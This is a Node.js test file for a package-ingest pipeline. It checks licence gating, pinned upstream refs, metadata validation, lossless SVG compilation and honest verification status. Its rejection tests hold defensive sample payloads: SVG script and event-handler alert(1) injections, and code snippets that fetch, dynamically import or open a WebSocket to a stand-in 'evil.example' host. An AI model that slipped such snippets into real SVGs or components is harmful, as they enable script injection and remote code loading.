#!/usr/bin/env node
/**
 * M7-02 self-test — proves the V2 pipeline and the honest inventory.
 *
 * Run: node scripts/test-v2-pipeline.mjs
 *
 * Covers:
 *   • all 130 legacy packages are accounted for, with zero fake `verified` claims
 *   • all 15 seeded V2 packages pass selectionMeta + digest integrity
 *   • rejection of unlicensed sources, `waves`, malicious code components and
 *     boilerplate `"Community SVG"` summaries
 *   • a clean animated SVG compiles losslessly with no injected bobbing
 *   • lifecycle staging never fabricates `passed: true`
 */

import { spawnSync } from "node:child_process";
import { existsSync, readFileSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { test } from "node:test";
import assert from "node:assert/strict";

import {
  ALLOWED_LICENSES,
  buildV2Package,
  computePayloadDigest,
  runStep1LicenseGate,
  runStep2LosslessRouting,
  runStep3SelectionMeta,
  runStep4Lifecycle,
  validateSelectionMeta,
  verifyPackageDigest,
} from "./ingest-v2-pipeline.mjs";
import { buildSeedPackages } from "./seed-v2-packages.mjs";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const CATALOG = join(ROOT, "catalog");
const SHA = `sha256:${"a".repeat(64)}`;

function readJson(path) {
  return JSON.parse(readFileSync(path, "utf8"));
}

const VALID_META = {
  intentSummary:
    "A compact animated accent card that reveals a single verify badge with a CSS keyframe pop.",
  domains: ["ui", "badge", "accent"],
  supportedAspects: ["16:9", "1:1"],
  recommendedFrames: [24, 120],
  capacity: { textSlots: 1, maxHeadlineChars: 40, acceptsMediaSlot: false },
  tempo: "snappy",
  negativeUseCases: ["photoreal b-roll", "long documentary sequence"],
  originTier: "community-verified",
};

const CLEAN_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 320 180" width="320" height="180">
  <style>
    @keyframes badge-pop { from { transform: scale(0.9); opacity: 0; } to { transform: scale(1); opacity: 1; } }
    .badge { animation: badge-pop 240ms ease-out both; }
  </style>
  <rect width="320" height="180" fill="#0b0f19"/>
  <circle cx="160" cy="90" r="34" fill="#22d3ee"/>
  <text x="160" y="97" text-anchor="middle" fill="#04121a" font-size="14">VERIFY</text>
</svg>`;

function cleanCandidate(overrides = {}) {
  return {
    id: "effect.test-verify-badge",
    version: "1.0.0",
    kind: "effect",
    title: "Test Verify Badge",
    description: "Animated verify badge used by the M7-02 pipeline self-test.",
    tags: ["effect", "badge", "test"],
    sourceRepo: "example-org/example-svgs",
    sourceUrl:
      "https://raw.githubusercontent.com/example-org/example-svgs/0123456789abcdef0123456789abcdef01234567/badge.svg",
    upstreamRef: "example-org/example-svgs@0123456789abcdef0123456789abcdef01234567",
    commit: "0123456789abcdef0123456789abcdef01234567",
    license: "MIT",
    originTier: "community-verified",
    attribution: "example-org/example-svgs (MIT) — verify badge",
    source: { type: "svg", content: CLEAN_SVG },
    slots: [],
    selectionMeta: VALID_META,
    ...overrides,
  };
}

/* ------------------------------------------------------------- inventory */

test("all 130 legacy packages are accounted for with zero fake verified claims", () => {
  const audit = readJson(join(CATALOG, "inventory-130-audit.json"));
  const index = readJson(join(ROOT, "index.json"));

  assert.equal(audit.totalPackages, 130);
  assert.equal(audit.packages.length, 130);
  assert.equal(index.items.length, 130);

  const auditedIds = new Set(audit.packages.map((pkg) => pkg.id));
  assert.equal(auditedIds.size, 130);
  for (const item of index.items) assert.ok(auditedIds.has(item.id), `missing audit for ${item.id}`);

  let classificationTotal = 0;
  for (const count of Object.values(audit.summary.classification)) classificationTotal += count;
  assert.equal(classificationTotal, 130, "classification counts must total exactly 130");
  assert.equal(audit.summary.classificationTotal, 130);
  assert.equal(audit.summary.lifecycleTotal, 130);

  assert.equal(audit.summary.hasRealRenderProof, 0);
  assert.equal(audit.summary.verifiedClaims, 0);
  assert.equal(audit.summary.hasOriginalSourceBytes, 0);
  assert.equal(audit.summary.isColorOnlyStyleReplacement, 39);
  assert.equal(audit.summary.usesUnexecutedWavesField, 110);
  assert.equal(audit.summary.usesUnsupportedWavesField, 110);
  assert.equal(audit.summary.classification["degraded-color-only"], 39);
  assert.equal(audit.summary.classification["degraded-unexecuted-waves"], 71);
  assert.equal(audit.summary.classification["unverified-generic-animation"], 20);
  assert.equal(audit.summary.classification["review-pending"], 0);

  const allowed = new Set([
    "degraded-color-only",
    "degraded-unexecuted-waves",
    "unverified-generic-animation",
    "review-pending",
  ]);
  for (const pkg of audit.packages) {
    assert.ok(allowed.has(pkg.classification), `bad classification for ${pkg.id}`);
    assert.equal(pkg.hasRealRenderProof, false, `${pkg.id} must not claim real render proof`);
    assert.equal(pkg.verifiedClaim, false);
    assert.ok(["collected", "review-pending"].includes(pkg.lifecycleStage));
    assert.equal(pkg.proofClaim.evidenceKind, pkg.hasRealRenderProof ? "frame-hash" : "bare-boolean-only");

    // The package file still exists with the index-committed digest.
    const packagePath = join(ROOT, pkg.path);
    assert.ok(existsSync(packagePath), `historical package missing: ${pkg.path}`);
    const file = readJson(packagePath);
    assert.equal(file.pin.digest, pkg.digest, `${pkg.id} historical digest changed`);
  }

  const stylePackages = audit.packages.filter((pkg) => pkg.isColorOnlyStyleReplacement);
  assert.equal(stylePackages.length, 39);
  for (const pkg of stylePackages) {
    assert.equal(pkg.classification, "degraded-color-only");
    assert.ok(pkg.nodeKinds.every((kind) => ["group", "rect", "circle"].includes(kind)));
  }
});

/* ---------------------------------------------------------------- seeds */

test("all 15 seeded V2 packages pass selectionMeta and digest integrity", () => {
  const expected = {
    "skill.S-01-director-storyboard": "skills",
    "skill.S-02-style-and-asset-router": "skills",
    "skill.S-03-motion-choreography": "skills",
    "skill.S-04-cinematic-ui-dp": "skills",
    "skill.S-05-voice-and-rhythm": "skills",
    "skill.S-06-visual-critic": "skills",
    "blender.frosted-glass-showcase": "environments",
    "blender.obsidian-metal-data-stage": "environments",
    "blender.storybook-miniature-diorama": "environments",
    "cel-anime.cyber-sunset": "styles",
    "cel-anime.mecha-dawn": "styles",
    "art-deco.gatsby-gold": "styles",
    "art-deco.emerald-metropolis": "styles",
    "ukiyo-e.great-wave": "styles",
    "ukiyo-e.autumn-fuji": "styles",
  };

  const found = new Map();
  for (const [id, dir] of Object.entries(expected)) {
    const path = join(ROOT, "packages", dir, `${id}@1.0.0.json`);
    assert.ok(existsSync(path), `missing seeded package ${path}`);
    found.set(id, readJson(path));
  }
  assert.equal(found.size, 15);

  for (const [id, pkg] of found) {
    assert.equal(pkg.pin.id, id);
    assert.equal(pkg.license, "Apache-2.0");
    assert.equal(pkg.provenance.license, "Apache-2.0");
    assert.equal(pkg.payload.provenance.license, "Apache-2.0");
    assert.ok(Array.isArray(pkg.slots), `${id} must declare slots`);
    assert.equal(pkg.payload.parameters.length, pkg.slots.length);

    const meta = validateSelectionMeta(pkg.selectionMeta);
    assert.equal(meta.ok, true, `${id} selectionMeta invalid: ${JSON.stringify(meta.issues)}`);
    assert.deepEqual(pkg.selectionMeta, pkg.payload.selectionMeta);

    assert.equal(pkg.payload.schemaVersion, 2);
    assert.equal(pkg.payload.content.kind, pkg.kind);
    assert.equal(pkg.lifecycle.lifecycleStage, "compiled");
    assert.equal(pkg.lifecycle.verificationStatus, "unverified");
    assert.equal(pkg.lifecycle.verified, false);
    assert.equal(pkg.lifecycle.renderProof, null);

    assert.equal(verifyPackageDigest(pkg), true, `${id} digest mismatch`);
    assert.equal(pkg.pin.digest, computePayloadDigest(pkg.payload));
    assert.match(pkg.pin.digest, /^sha256:[0-9a-f]{64}$/);

    // No fabricated proof anywhere.
    assert.equal(pkg.proof, undefined);
    assert.equal(JSON.stringify(pkg.lifecycle.renderProof), "null");
  }

  const v2Index = readJson(join(CATALOG, "v2-index.json"));
  assert.equal(v2Index.schemaVersion, 2);
  assert.equal(v2Index.totalCount, 15);
  assert.deepEqual(
    v2Index.items.map((item) => item.id).sort(),
    [...Object.keys(expected)].sort(),
  );
  for (const item of v2Index.items) {
    assert.equal(item.digest, found.get(item.id).pin.digest);
    assert.equal(item.lifecycleStage, "compiled");
    assert.equal(item.verificationStatus, "unverified");
    assert.equal(item.category, expected[item.id]);
  }
});

test("seed builder is idempotent and reports zero failures", () => {
  const { packages, failures } = buildSeedPackages();
  assert.equal(failures.length, 0);
  assert.equal(packages.length, 15);
  for (const pkg of packages) assert.equal(verifyPackageDigest(pkg), true);
});

/* ------------------------------------------------------------ rejections */

test("pipeline rejects an unlicensed repository", () => {
  for (const license of ["GPL-3.0", "UNLICENSED", "", undefined]) {
    const result = runStep1LicenseGate(cleanCandidate({ license }));
    assert.equal(result.ok, false);
    assert.ok(
      result.issues.some((entry) => entry.code === "LICENSE_NOT_ALLOWED"),
      `license ${license} must be rejected`,
    );
  }
  for (const license of ALLOWED_LICENSES) {
    assert.equal(runStep1LicenseGate(cleanCandidate({ license })).ok, true);
  }
});

test("pipeline rejects a floating (unpinned) upstream ref", () => {
  const result = runStep1LicenseGate(
    cleanCandidate({ upstreamRef: "example-org/example-svgs@main", commit: undefined }),
  );
  assert.equal(result.ok, false);
  assert.ok(result.issues.some((entry) => entry.code === "UPSTREAM_REF_NOT_PINNED"));
});

test("pipeline rejects a waves field in SVG", () => {
  const svg = `<svg xmlns="http://www.w3.org/2000/svg"><g waves='[{"property":"translateY"}]'></g></svg>`;
  const result = runStep2LosslessRouting({ source: { type: "svg", content: svg } });
  assert.equal(result.ok, false);
  assert.ok(result.issues.some((entry) => entry.code === "SVG_WAVES_FORBIDDEN"));
});

test("pipeline rejects script and event-handler SVG", () => {
  const script = runStep2LosslessRouting({
    source: { type: "svg", content: `<svg><script>alert(1)</script></svg>` },
  });
  assert.equal(script.ok, false);
  assert.ok(script.issues.some((entry) => entry.code === "SVG_SCRIPT_FORBIDDEN"));

  const handler = runStep2LosslessRouting({
    source: { type: "svg", content: `<svg><rect onmouseover="alert(1)"/></svg>` },
  });
  assert.equal(handler.ok, false);
  assert.ok(handler.issues.some((entry) => entry.code === "SVG_EVENT_HANDLER_FORBIDDEN"));
});

test("pipeline rejects Math.random and fetch code components", () => {
  for (const [snippet, api] of [
    ["const n = Math.random();", "Math.random"],
    ["const r = await fetch('https://evil.example');", "fetch"],
    ["const x = eval('1+1');", "eval"],
    ["const f = new Function('return 1');", "Function"],
    ["import('https://evil.example/x.js');", "dynamic import()"],
    ['const ws = new WebSocket("wss://evil.example");', "WebSocket"],
    ["const port = process.env.PORT;", "process"],
    ["const fs = require('node:fs');", "require"],
    ["const t = Date.now();", "Date.now"],
  ]) {
    const result = runStep2LosslessRouting({
      source: { type: "code", language: "tsx", content: snippet },
    });
    assert.equal(result.ok, false, `${api} must be rejected`);
    assert.ok(
      result.issues.some((entry) => entry.code === "CODE_FORBIDDEN_API"),
      `${api} must produce CODE_FORBIDDEN_API`,
    );
  }

  const clean = runStep2LosslessRouting({
    source: {
      type: "code",
      language: "tsx",
      content: "export const Badge = ({ label }: { label: string }) => <span>{label}</span>;",
    },
  });
  assert.equal(clean.ok, true);
});

test('pipeline rejects a "Community SVG" boilerplate summary', () => {
  const result = validateSelectionMeta({
    ...VALID_META,
    intentSummary: "Community SVG",
  });
  assert.equal(result.ok, false);
  assert.ok(result.issues.some((entry) => entry.code === "SELECTION_SUMMARY_BOILERPLATE"));
});

test("pipeline rejects incomplete or malformed selectionMeta", () => {
  const missing = validateSelectionMeta({ intentSummary: "Concrete enough description here" });
  assert.equal(missing.ok, false);
  assert.ok(missing.issues.some((entry) => entry.code === "SELECTION_MISSING_KEY"));

  const inverted = validateSelectionMeta({
    ...VALID_META,
    recommendedFrames: [120, 24],
  });
  assert.equal(inverted.ok, false);
  assert.ok(inverted.issues.some((entry) => entry.code === "SELECTION_FRAMES_INVERTED"));

  const badAspect = validateSelectionMeta({
    ...VALID_META,
    supportedAspects: ["4:3"],
  });
  assert.equal(badAspect.ok, false);

  const unknownKey = validateSelectionMeta({ ...VALID_META, secret: true });
  assert.equal(unknownKey.ok, false);
  assert.ok(unknownKey.issues.some((entry) => entry.code === "SELECTION_UNKNOWN_KEY"));
});

/* ----------------------------------------------------- lossless compile */

test("a clean animated SVG compiles losslessly without injected bobbing", () => {
  const result = runStep2LosslessRouting({
    source: { type: "svg", content: CLEAN_SVG },
    contentKind: "svg-source",
  });
  assert.equal(result.ok, true);
  assert.equal(result.route, "svg");
  assert.equal(result.injectedMotion, false);
  assert.equal(result.capabilityGaps.length, 0);
  assert.equal(result.capabilities.hasCssAnimation, true);
  assert.ok(result.capabilities.cssKeyframes.includes("badge-pop"));

  // Byte-preserving: the exact source text is retained.
  assert.equal(result.content.xml, CLEAN_SVG);
  assert.equal(result.content.byteLength, Buffer.byteLength(CLEAN_SVG, "utf8"));

  // No synthesized motion keys were added.
  const serialized = JSON.stringify(result.content);
  assert.equal(/"waves"\s*:/.test(serialized), false);
  assert.equal(/"animate"\s*:/.test(serialized), false);
  assert.equal(/\bsin\b/.test(serialized), false);
  assert.equal(/translateY\s*:\s*-?\d+/.test(serialized), false);
});

test("unsupported SVG features become explicit capability gaps, not invented motion", () => {
  const svg =
    `<svg xmlns="http://www.w3.org/2000/svg"><filter id="f"></filter>` +
    `<rect width="10" height="10" filter="url(#f)">` +
    `<animate attributeName="x" from="0" to="10" dur="1s"/></rect></svg>`;
  const result = runStep2LosslessRouting({ source: { type: "svg", content: svg } });
  assert.equal(result.ok, true);
  assert.ok(result.capabilityGaps.includes("svg-filter"));
  assert.ok(result.capabilityGaps.includes("smil-animation"));
  assert.equal(result.injectedMotion, false);
});

/* ------------------------------------------------------------- full run */

test("full pipeline builds a compiled, unverified V2 package", () => {
  const result = buildV2Package(cleanCandidate());
  assert.equal(result.ok, true, JSON.stringify(result.issues));
  const pkg = result.package;
  assert.equal(pkg.lifecycle.lifecycleStage, "compiled");
  assert.equal(pkg.lifecycle.verificationStatus, "unverified");
  assert.equal(pkg.lifecycle.verified, false);
  assert.equal(pkg.lifecycle.renderProof, null);
  assert.equal(verifyPackageDigest(pkg), true);
  assert.equal(pkg.payload.content.xml, CLEAN_SVG);
  assert.equal(pkg.payload.content.injectedMotion, undefined);
  assert.equal(pkg.payload.kind, "effect");
});

test("a claimed passed:true without frame hashes is downgraded, never published", () => {
  const result = buildV2Package(cleanCandidate({ proof: { passed: true, checks: ["looks-good"] } }));
  assert.equal(result.ok, true);
  const pkg = result.package;
  assert.equal(pkg.lifecycle.lifecycleStage, "compiled");
  assert.equal(pkg.lifecycle.verificationStatus, "unverified");
  assert.equal(pkg.lifecycle.verified, false);
  assert.equal(pkg.lifecycle.downgradedPassedClaim, true);
  assert.equal(pkg.proof, undefined);
  assert.equal(pkg.payload.proof, undefined);
});

test("real frame hashes bound to the payload digest produce a verified lifecycle", () => {
  const first = buildV2Package(cleanCandidate());
  assert.equal(first.ok, true);
  const digest = first.package.pin.digest;

  const verified = buildV2Package(
    cleanCandidate({
      renderEvidence: {
        payloadDigest: digest,
        frameHashes: [SHA, `sha256:${"b".repeat(64)}`],
        renderer: "test-renderer",
        verifiedAt: "2026-11-28T00:00:00.000Z",
      },
    }),
  );
  assert.equal(verified.ok, true);
  assert.equal(verified.package.pin.digest, digest, "evidence must not change the payload digest");
  assert.equal(verified.package.lifecycle.lifecycleStage, "verified");
  assert.equal(verified.package.lifecycle.verificationStatus, "verified");
  assert.equal(verified.package.lifecycle.renderProof.frameCount, 2);

  // Evidence bound to a different digest must not verify.
  const mismatched = runStep4Lifecycle(digest, {
    renderEvidence: {
      payloadDigest: `sha256:${"c".repeat(64)}`,
      frameHashes: [SHA],
    },
  });
  assert.equal(mismatched.lifecycleStage, "compiled");
});

test("pipeline rejects a missing fixed commit/upstream ref end-to-end", () => {
  const result = buildV2Package(
    cleanCandidate({ upstreamRef: "example-org/example-svgs@main", commit: undefined }),
  );
  assert.equal(result.ok, false);
  assert.ok(result.issues.some((entry) => entry.code === "UPSTREAM_REF_NOT_PINNED"));
});

/* ----------------------------------------------------------------- CLI */

test("CLI --help exits 0", () => {
  const run = spawnSync(process.execPath, [join(ROOT, "scripts", "ingest-v2-pipeline.mjs"), "--help"], {
    cwd: ROOT,
    encoding: "utf8",
  });
  assert.equal(run.status, 0);
  assert.match(run.stdout, /V2 lossless ingest pipeline/);
  assert.match(run.stdout, /Step 4|4 honest lifecycle|honest lifecycle/i);
});
